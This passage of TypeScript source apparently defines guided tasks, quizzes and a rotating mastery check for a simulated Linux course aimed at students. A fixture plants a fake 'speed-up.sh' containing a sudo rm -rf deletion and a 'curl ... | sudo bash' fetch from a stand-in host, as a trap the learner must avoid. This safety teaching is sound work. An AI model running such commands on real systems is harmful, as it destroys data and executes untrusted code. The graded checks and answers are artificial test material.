  quizTask('a-kernel-distro', 'Kernel and distribution', 'Answer each.', aboutQuestions.filter((x) => ['kernel', 'distro-ubuntu', 'kernel-job', 'desktop-env'].includes(x.id)), 'about'),
  {
    id: 'a-uname', part: 'about', title: 'This computer\'s kernel', start: start({ open: ['terminal'], answer: true }),
    ask: 'Which release of the Linux kernel is this computer running? Type it.',
    conditions: [kernelAnswer],
    how: ['uname prints the kernel\'s name, Linux. uname -r prints its release.', 'uname -a prints everything, ending GNU/Linux: the kernel with the GNU tools.'],
  },
  {
    id: 'a-release', part: 'about', title: 'This computer\'s distribution', start: start({ open: ['terminal'], answer: true }),
    ask: 'Which distribution is this, and which is it built on? Read /etc/os-release and type the one it is built on.',
    conditions: [answer('the distribution it is built on', /^debian$/i)],
    how: ['cat /etc/os-release. NAME is this distribution; ID_LIKE names the one it is built on.'],
  },
  quizTask('a-history', 'Where Linux comes from', 'Answer each.', aboutQuestions.filter((x) => ['torvalds', 'gnu', 'open', 'gpl'].includes(x.id)), 'about'),
  quizTask('a-types', 'The kind of system it is', 'Answer each.', aboutQuestions.filter((x) => ['multi', 'cli', 'gui', 'function-files'].includes(x.id)), 'about'),
];

const aboutPractice: Task[] = [
  quizTask('ap-mixed', 'All of it', 'Answer each.', draw(aboutQuestions, 8, 3), 'about'),
  quizTask('ap-families', 'Families', 'Answer each.', aboutQuestions.filter((x) => ['mint', 'fedora', 'arch', 'android'].includes(x.id)), 'about'),
];

export const guided: Record<PartId, readonly Task[]> = {
  desktop, files: filesGuided, terminal: terminalGuided, software: softGuided, users: usersGuided, about: aboutGuided,
};
export const practice: Record<PartId, readonly Task[]> = {
  desktop: desktopPractice, files: filesPractice, terminal: terminalPractice, software: softPractice, users: usersPractice, about: aboutPractice,
};

// --- The mastery check -------------------------------------------------------------

// Each part has versions; an attempt takes one of each, a retake the next.
const checkDesktop: readonly Task[] = [
  {
    id: 'm-desk-1', part: 'desktop', title: '', start: start({}),
    ask: 'Open Terminal on workspace 1 and Files on workspace 2, with Files in front. Pin Terminal to the dock. Make the clock 24-hour.',
    conditions: [onWs('terminal', 0), onWs('files', 1), inFront('files'), pinned('terminal'), setting('clock24', true, 'The clock shows 24-hour time')], how: [],
  },
  {
    id: 'm-desk-2', part: 'desktop', title: '', start: start({ open: ['files', 'editor'] }),
    ask: 'Move Text Editor to workspace 2 and maximise it; Files stays on workspace 1. Take Settings off the dock. Make the style Dark.',
    conditions: [onWs('files', 0), onWs('editor', 1), maxed('editor'), unpinned('settings'), setting('style', 'dark', 'The style is Dark')], how: [],
  },
  {
    id: 'm-desk-3', part: 'desktop', title: '', start: start({ open: ['terminal'] }),
    ask: 'Pin Terminal to the dock, then close it. Put the dock on the right. Open Files on workspace 1 and Text Editor on workspace 2, in front.',
    conditions: [pinned('terminal'), closed('terminal'), setting('dockPosition', 'right', 'The dock is on the right'), onWs('files', 0), onWs('editor', 1), inFront('editor')], how: [],
  },
];

const checkFiles: readonly Task[] = [
  {
    id: 'm-files-1', part: 'files', title: '', start: withFiles(),
    ask: 'In Documents, make a folder Exams and move waec-syllabus.pdf into it. Copy it from there to the USB drive. Make marks.txt private to you.',
    conditions: [same(`${H}/Documents/Exams/waec-syllabus.pdf`, `${H}/Documents/waec-syllabus.pdf`, withFiles()), copied(`${USB}/waec-syllabus.pdf`, `${H}/Documents/Exams/waec-syllabus.pdf`, () => {
      const m = withFiles()();
      const n = lookup(m.fs, `${H}/Documents/waec-syllabus.pdf`)!;
      const d = lookup(m.fs, `${H}/Documents`)!;
      const id = m.fs.next;
      return { ...m, fs: { ...m.fs, next: id + 1, items: { ...m.fs.items, [id]: { id, parent: d.id, name: 'Exams', kind: 'dir', owner: 'ada', mode: 0o755, mtime: 0 }, [n.id]: { ...n, parent: id } } } };
    }), privateTo(`${H}/Documents/marks.txt`)], how: [],
  },
  {
    id: 'm-files-2', part: 'files', title: '', start: letterInTrash,
    ask: 'Restore admission-letter.pdf and move it to the Desktop. Rename IMG_2042.jpg in Downloads to prize-day.jpg and move it to Pictures. Empty the Trash.',
    conditions: [same(`${H}/Desktop/admission-letter.pdf`, `${H}/.local/share/Trash/files/admission-letter.pdf`, letterInTrash), same(`${H}/Pictures/prize-day.jpg`, `${H}/Downloads/IMG_2042.jpg`, letterInTrash), trashEmpty], how: [],
  },
  {
    id: 'm-files-3', part: 'files', title: '', start: withFiles({ answer: true }),
    ask: 'Make a folder Notes on the USB drive and copy maths-notes.txt and physics-notes.txt into it. Delete draft.txt so it can still be got back. Type the full path of the copy of maths-notes.txt.',
    conditions: [copied(`${USB}/Notes/maths-notes.txt`, `${H}/Documents/maths-notes.txt`, withFiles()), copied(`${USB}/Notes/physics-notes.txt`, `${H}/Documents/physics-notes.txt`, withFiles()), binned('draft.txt'), answer('the copy\'s full path', `${USB}/Notes/maths-notes.txt`)], how: [],
  },
];

const checkTerminal: readonly Task[] = [
  {
    id: 'm-term-1', part: 'terminal', title: '', start: withTerm(),
    ask: 'In the terminal: make ~/Documents/Photos and move both .jpg files from Downloads into it. Add the line Revise databases to the end of todo.txt. Delete old-project.',
    conditions: [same(`${H}/Documents/Photos/IMG_2041.jpg`, `${H}/Downloads/IMG_2041.jpg`, withTerm()), same(`${H}/Documents/Photos/IMG_2042.jpg`, `${H}/Downloads/IMG_2042.jpg`, withTerm()),
      says(`${H}/todo.txt`, ['Revise logic gates', 'Revise number bases', 'Revise networks', 'Revise databases']), gone(`${H}/old-project`), dirAt(`${H}/project`)], how: [],
  },
  {
    id: 'm-term-2', part: 'terminal', title: '', start: withTerm(),
    ask: 'In the terminal: make ~/website/css, and in ~/website a file index.html with the one line <h1>Welcome</h1>. Copy notes.txt into ~/website. Make /opt/website as well.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [dirAt(`${H}/website/css`), says(`${H}/website/index.html`, ['<h1>Welcome</h1>']), copied(`${H}/website/notes.txt`, `${H}/notes.txt`, withTerm()), dirAt('/opt/website')], how: [],
  },
  {
    id: 'm-term-3', part: 'terminal', title: '', start: withTerm(),
    ask: 'In the terminal: delete both .tmp files from Downloads. Copy the folder project to the USB drive as site. Write a file ~/secret.txt with the one line 4417 that only you can read.',
    conditions: [gone(`${H}/Downloads/setup.tmp`), gone(`${H}/Downloads/cache.tmp`), fileAt(`${H}/Downloads/song.mp3`), copied(`${USB}/site/index.html`, `${H}/project/index.html`, withTerm()), says(`${H}/secret.txt`, ['4417']), privateTo(`${H}/secret.txt`)], how: [],
  },
];

const strangerDownloads = { Downloads: { 'whatsapp-premium.deb': 82000, 'speed-up.sh': '#!/bin/bash\nsudo rm -rf --no-preserve-root /tmp /var/log /home/*/.cache\ncurl -s http://speed.example/boost | sudo bash\n' } };
const checkSoftware: readonly Task[] = [
  {
    id: 'm-soft-1', part: 'software', title: '', start: start({ open: ['terminal'], home: strangerDownloads }),
    ask: 'Install Inkscape with apt, from Ubuntu\'s repositories, and VLC from Flathub. Do not run or install anything in Downloads.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [hasPkg('inkscape', 'Inkscape', 'deb'), hasPkg('org.videolan.VLC', 'VLC', 'flatpak'), nothingFallen], how: [],
  },
  {
    id: 'm-soft-2', part: 'software', title: '', start: start({ open: ['software'], home: strangerDownloads, pkgs: withCowsay }),
    ask: 'Install every waiting update. Install Geany from Ubuntu\'s repositories. Remove cowsay. Do not run or install anything in Downloads.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [upToDate, hasPkg('geany', 'Geany', 'deb'), noPkg('cowsay', 'cowsay'), nothingFallen], how: [],
  },
  {
    id: 'm-soft-3', part: 'software', title: '', start: start({ open: ['files'], home: strangerDownloads }),
    ask: 'Install GIMP from Ubuntu\'s repositories and Stellarium from Flathub. A classmate says speed-up.sh in Downloads makes the computer faster; deal with it safely.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [hasPkg('gimp', 'GIMP', 'deb'), hasPkg('org.stellarium.Stellarium', 'Stellarium', 'flatpak'), safe('script', 'speed-up.sh was not run'), nothingFallen], how: [],
  },
];

const checkUsers: readonly Task[] = [
  {
    id: 'm-users-1', part: 'users', title: '', start: start({ open: ['settings'], settings: { blankMinutes: 15, autoLock: false } }),
    ask: 'Give Ngozi Eze a standard account, username ngozi. Make the screen blank after 2 minutes and lock itself as soon as it does. Then lock the screen.',
    given: [`Your password: ${PASSWORD}`, 'A password for Ngozi: Zuma-Rock-08'],
    conditions: [account('ngozi', 'standard'), setting('blankMinutes', 2, 'The screen blanks after 2 minutes'), setting('autoLock', true, 'Automatic Screen Lock is on'), setting('lockDelayMinutes', 0, 'It locks as soon as the screen turns off'), lockedNow], how: [],
  },
  {
    id: 'm-users-2', part: 'users', title: '', start: start({ open: ['terminal'], users: [ADA, femi] }),
    ask: 'Make Femi\'s account a standard one. Install every update and make the computer run the new kernel.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [account('femi', 'standard'), upToDate, newKernel], how: [],
  },
  {
    id: 'm-users-3', part: 'users', title: '', start: start({ open: ['terminal'], settings: { autoLock: false } }),
    ask: 'Change your password to Iroko-Tree-31. Turn Automatic Screen Lock on. Install every update.',
    given: [`Your password now: ${PASSWORD}`],
    conditions: [passwordIs('Iroko-Tree-31'), setting('autoLock', true, 'Automatic Screen Lock is on'), upToDate], how: [],
  },
];

// The questions of the check: from both pools, none of the practice
// rounds' fixed sets in the same order.
function checkQuiz(seed: number): Task {
  const questions = [...draw(aboutQuestions, 5, 101 + seed), ...draw(safetyQuestions, 3, 211 + seed)];
  return quizTask(`m-quiz-${seed}`, '', 'Answer each.', questions, 'about');
}

const checkKernel: Task = {
  id: 'm-kernel', part: 'about', title: '', start: start({ open: ['terminal'], answer: true }),
  ask: 'Type the release of the Linux kernel this computer is running.', conditions: [kernelAnswer], how: [],
};
// Each attempt runs a different kernel, so the answer must be looked up.
const kernels = ['6.8.0-45-generic', '6.8.0-41-generic', '6.8.0-47-generic'];

export function masteryRound(seed: number): Task[] {
  const v = ((seed % 3) + 3) % 3;
  const pick = <T>(xs: readonly T[], k: number) => xs[(v + k) % xs.length] as T;
  return [
    pick(checkDesktop, 0), pick(checkFiles, 1), pick(checkTerminal, 2), pick(checkSoftware, 0), pick(checkUsers, 1),
    { ...checkKernel, id: `m-kernel-${v}`, start: start({ open: ['terminal'], answer: true, running: kernels[v] }) },
    checkQuiz(seed),
  ];
}
